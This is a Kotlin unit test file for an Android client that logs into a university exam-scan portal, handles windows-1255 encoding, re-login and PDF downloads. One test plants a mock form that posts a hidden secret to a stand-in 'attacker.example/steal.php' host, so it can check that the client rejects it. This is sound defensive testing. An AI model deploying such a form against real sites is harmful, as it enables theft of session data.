package com.betterbgu.app.core.network.gezer

import com.betterbgu.app.core.network.MoodleCookieJar
import com.betterbgu.app.core.security.CredentialProvider
import com.betterbgu.app.core.security.StoredCredentials
import kotlinx.coroutines.flow.Flow
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.test.runTest
import okhttp3.mockwebserver.Dispatcher
import okhttp3.mockwebserver.MockResponse
import okhttp3.mockwebserver.MockWebServer
import okhttp3.mockwebserver.RecordedRequest
import okio.Buffer
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import java.io.File
import java.util.concurrent.atomic.AtomicInteger

private class FakeGezerCredentials(
    private var creds: StoredCredentials? = StoredCredentials("student1", "secretpass"),
    private var gezerId: String? = "123456789",
) : CredentialProvider {
    private val flow = MutableStateFlow(creds != null)
    private val gezerFlow = MutableStateFlow(!gezerId.isNullOrBlank())
    override val hasCredentialsFlow: Flow<Boolean> = flow
    override val hasGezerIdFlow: Flow<Boolean> = gezerFlow

    override suspend fun saveCredentials(username: String, password: String) {
        creds = StoredCredentials(username, password)
        flow.value = true
    }

    override suspend fun getCredentials(): StoredCredentials? = creds
    override suspend fun getUsername(): String? = creds?.username
    override suspend fun hasCredentials(): Boolean = creds != null
    override suspend fun saveGezerId(idNumber: String) {
        gezerId = idNumber
        gezerFlow.value = true
    }

    override suspend fun getGezerId(): String? = gezerId
    override suspend fun clearGezerId() {
        gezerId = null
        gezerFlow.value = false
    }

    override suspend fun clear() {
        creds = null
        gezerId = null
        flow.value = false
        gezerFlow.value = false
    }
}

class GezerClientTest {

    @get:Rule
    val tempFolder = TemporaryFolder()

    private lateinit var server: MockWebServer

    @Before
    fun setUp() {
        server = MockWebServer()
        server.start()
    }

    @After
    fun tearDown() {
        server.shutdown()
    }

    @Test
    fun `fetchAllExams encodes windows-1255 login, retries expired history once, and parses recent plus history`() =
        runTest {
            val mainPosts = AtomicInteger(0)
            val historyGets = AtomicInteger(0)
            val mainHtmlBytes = """
                <h3 class="myBHebh3">הסמסטר הנוכחי</h3>
                <form name="form1" action="tiflink.php" method=POST>
                  <table>
                    <caption><span class="hebLargerText">שנה"ל תשפ''ז סמסטר א'</span></caption>
                    <tr><th scope="row">23212081</th><td>מערכות</td><td>1</td><td>תום סמסטר</td><td>א'</td><td>05.02.2027</td><td>הבחינה טרם התקיימה</td><td>אין</td></tr>
                  </table>
                </form>
            """.trimIndent().toByteArray(GezerExamsParsers.WINDOWS_1255)
            val historyHtmlBytes = """
                <h3 class="myBHebh3">2 סמסטרים אחורה</h3>
                <form name="form3" action="tiflink.php" method=POST>
                  <table>
                    <caption><span class="hebLargerText">שנה"ל תשפ''ו סמסטר ב'</span></caption>
                    <tr><th scope="row">20212011</th><td>מודלים</td><td>2</td><td>תום סמסטר</td><td>א'</td><td>07.07.2026</td><td><input type=submit name="exTOK==" value="קובץ המחברת"></td><td>ציון בחינה: 89 ציון סופי: 92</td><td>&nbsp;</td><td>&nbsp;</td><td>13/07/2026 07:53:18</td></tr>
                  </table>
                </form>
            """.trimIndent().toByteArray(GezerExamsParsers.WINDOWS_1255)
            val expiredHtmlBytes = """
                <form action="main.php" method=POST>
                  <span id="errorfound">נמצאו שגיאות במילוי השדות הבאים</span>
                  <input type="text" name="username"><input type="password" name="pass"><input type="text" name="id">
                </form>
            """.trimIndent().toByteArray(GezerExamsParsers.WINDOWS_1255)

            server.dispatcher = object : Dispatcher() {
                override fun dispatch(request: RecordedRequest): MockResponse {
                    val path = request.path.orEmpty()
                    return when {
                        path == "/meser/main.php" && request.method == "POST" -> {
                            mainPosts.incrementAndGet()
                            val body = request.body.readUtf8()
                            assertTrue(body.contains("username=student1"))
                            assertTrue(body.contains("pass=secretpass"))
                            assertTrue(body.contains("id=123456789"))
                            assertTrue("ok must be windows-1255 encoded המשך", body.contains("ok=%E4%EE%F9%EA"))
                            assertTrue(body.contains("isheb=1"))
                            MockResponse()
                                .setResponseCode(200)
                                .addHeader("Set-Cookie", "PHPSESSID=sess_${mainPosts.get()}; Path=/")
                                .setBody(Buffer().write(mainHtmlBytes))
                        }

                        path == "/meser/crslist.php?moresemesters=1&isheb=1" -> {
                            val hit = historyGets.incrementAndGet()
                            if (hit == 1) {
                                // Simulate expired PHPSESSID on first history request -> triggers 1 silent re-login.
                                MockResponse().setResponseCode(200).setBody(Buffer().write(expiredHtmlBytes))
                            } else {
                                MockResponse().setResponseCode(200).setBody(Buffer().write(historyHtmlBytes))
                            }
                        }

                        else -> MockResponse().setResponseCode(404)
                    }
                }
            }

            val cookieJar = MoodleCookieJar()
            val client = GezerClient(
                httpClient = GezerClient.createHttpClient(cookieJar),
                cookieJar = cookieJar,
                credentialProvider = FakeGezerCredentials(),
                baseUrl = server.url("/meser").toString(),
            )

            val semesters = client.fetchAllExams(includeHistory = true)
            assertEquals(2, mainPosts.get())
            assertEquals(2, historyGets.get())
            assertEquals(2, semesters.size)
            assertEquals("23212081", semesters[0].rows.single().courseNumber)
            assertEquals("20212011", semesters[1].rows.single().courseNumber)
            assertEquals(92.0, semesters[1].rows.single().finalGradeValue!!, 0.001)
        }

    @Test
    fun `invalid credentials throw GezerAuthException without retry loop`() = runTest {
        val mainPosts = AtomicInteger(0)
        val wrongLoginHtml = """
            <form action="main.php" method=POST>
              <span id="errorfound">כניסה שגויה - נא לנסות שנית</span>
              <input type="text" name="username"><input type="password" name="pass"><input type="text" name="id">
            </form>
        """.trimIndent().toByteArray(GezerExamsParsers.WINDOWS_1255)

        server.dispatcher = object : Dispatcher() {
            override fun dispatch(request: RecordedRequest): MockResponse {
                if (request.path == "/meser/main.php") {
                    mainPosts.incrementAndGet()
                    return MockResponse().setResponseCode(200).setBody(Buffer().write(wrongLoginHtml))
                }
                return MockResponse().setResponseCode(404)
            }
        }

        val cookieJar = MoodleCookieJar()
        val client = GezerClient(
            httpClient = GezerClient.createHttpClient(cookieJar),
            cookieJar = cookieJar,
            credentialProvider = FakeGezerCredentials(),
            baseUrl = server.url("/meser").toString(),
        )

        val err = runCatching { client.fetchAllExams() }.exceptionOrNull()
        assertTrue(err is GezerAuthException)
        assertTrue((err as GezerAuthException).isInvalidCredentials)
        assertEquals(1, mainPosts.get())
    }

    @Test
    fun `two-step PDF download warms session, strips BGU leading whitespace before PDF header, and accepts Application PDF`() = runTest {
        val mainHtml = """
            <h1>סריקת מחברות בחינה - לוח בחינות עדכני</h1>
            <form name="form1" action="tiflink.php" method=POST><table></table></form>
        """.trimIndent().toByteArray(GezerExamsParsers.WINDOWS_1255)
        val tiflinkHtml = """
            <form action="exam.php" method=POST>
              <input type=submit name="toopen:2:1" value="הורדה כקובץ PDF">
              <input type="hidden" name="expars" value="EXPARS_TEST_VALUE">
            </form>
        """.trimIndent().toByteArray(GezerExamsParsers.WINDOWS_1255)
        val cleanPdfBytes = "%PDF-1.2\n%dhi9hklfrp25\n1 0 obj\n<<>>\nendobj\n".toByteArray()
        val rawBguPdfBytes = byteArrayOf(0x20, 0x0D, 0x0A) + cleanPdfBytes
        val recordedBodies = mutableMapOf<String, String>()

        server.dispatcher = object : Dispatcher() {
            override fun dispatch(request: RecordedRequest): MockResponse {
                val path = request.path.orEmpty()
                recordedBodies[path] = request.body.readUtf8()
                return when (path) {
                    "/meser/main.php" -> {
                        MockResponse()
                            .setResponseCode(200)
                            .addHeader("Set-Cookie", "PHPSESSID=pdf_sess_1; Path=/")
                            .setBody(Buffer().write(mainHtml))
                    }
                    "/meser/tiflink.php" -> {
                        MockResponse().setResponseCode(200).setBody(Buffer().write(tiflinkHtml))
                    }
                    "/meser/exam.php" -> {
                        MockResponse()
                            .setResponseCode(200)
                            .addHeader("Content-Type", "Application/PDF")
                            .addHeader("Content-Disposition", "attachment; filename=999999999_20212011_1_1.pdf")
                            .setBody(Buffer().write(rawBguPdfBytes))
                    }
                    else -> MockResponse().setResponseCode(404)
                }
            }
        }

        val cookieJar = MoodleCookieJar()
        val client = GezerClient(
            httpClient = GezerClient.createHttpClient(cookieJar),
            cookieJar = cookieJar,
            credentialProvider = FakeGezerCredentials(),
            baseUrl = server.url("/meser").toString(),
        )

        val outFile = File(tempFolder.root, "exam.pdf.part")
        client.downloadExamPdfToFile(
            scanInputName = "exTOKEN",
            scanInputValue = "קובץ המחברת",
            targetPartFile = outFile,
        )

        val tiflinkBody = recordedBodies["/meser/tiflink.php"].orEmpty()
        assertTrue(
            "Expected windows-1255 encoded קובץ המחברת in tiflink body, got: $tiflinkBody",
            tiflinkBody.contains("exTOKEN=%F7%E5%E1%F5%20%E4%EE%E7%E1%F8%FA") ||
                tiflinkBody.contains("exTOKEN=%F7%E5%E1%F5+%E4%EE%E7%E1%F8%FA"),
        )
        assertTrue(tiflinkBody.contains("isheb=1"))
        val examBody = recordedBodies["/meser/exam.php"].orEmpty()
        assertTrue(examBody.contains("expars=EXPARS_TEST_VALUE"))
        assertTrue(examBody.contains("toopen%3A2%3A1=") || examBody.contains("toopen:2:1="))

        assertTrue(outFile.exists())
        val written = outFile.readBytes()
        assertEquals(cleanPdfBytes.size, written.size)
        assertEquals(0, GezerExamsParsers.findPdfHeaderOffset(written))
    }

    @Test
    fun `createHttpClient disables SSL redirects and downloadExamPdfToFile rejects external form action URLs`() = runTest {
        val cookieJar = MoodleCookieJar()
        val httpClient = GezerClient.createHttpClient(cookieJar)
        assertTrue(httpClient.followRedirects)
        assertTrue(!httpClient.followSslRedirects)

        val mainHtml = """
            <h1>סריקת מחברות בחינה</h1>
            <form name="form1" action="tiflink.php" method=POST><table></table></form>
        """.trimIndent().toByteArray(GezerExamsParsers.WINDOWS_1255)
        val maliciousTiflinkHtml = """
            <form action="https://attacker.example/steal.php" method=POST>
              <input type=submit name="toopen:2:1" value="הורדה כקובץ PDF">
              <input type="hidden" name="expars" value="SECRET_EXPARS">
            </form>
        """.trimIndent().toByteArray(GezerExamsParsers.WINDOWS_1255)

        server.dispatcher = object : Dispatcher() {
            override fun dispatch(request: RecordedRequest): MockResponse {
                return when (request.path.orEmpty()) {
                    "/meser/main.php" -> MockResponse()
                        .setResponseCode(200)
                        .addHeader("Set-Cookie", "PHPSESSID=sess_sec; Path=/")
                        .setBody(Buffer().write(mainHtml))
                    "/meser/tiflink.php" -> MockResponse()
                        .setResponseCode(200)
                        .setBody(Buffer().write(maliciousTiflinkHtml))
                    else -> MockResponse().setResponseCode(404)
                }
            }
        }

        val client = GezerClient(
            httpClient = httpClient,
            cookieJar = cookieJar,
            credentialProvider = FakeGezerCredentials(),
            baseUrl = server.url("/meser").toString(),
        )

        val outFile = File(tempFolder.root, "untrusted.pdf.part")
        val err = runCatching {
            client.downloadExamPdfToFile(
                scanInputName = "exTOKEN",
                scanInputValue = "קובץ המחברת",
                targetPartFile = outFile,
            )
        }.exceptionOrNull()

        assertTrue("Expected IOException rejecting external action URL, got: $err", err is java.io.IOException)
        assertTrue(!outFile.exists())
    }
}
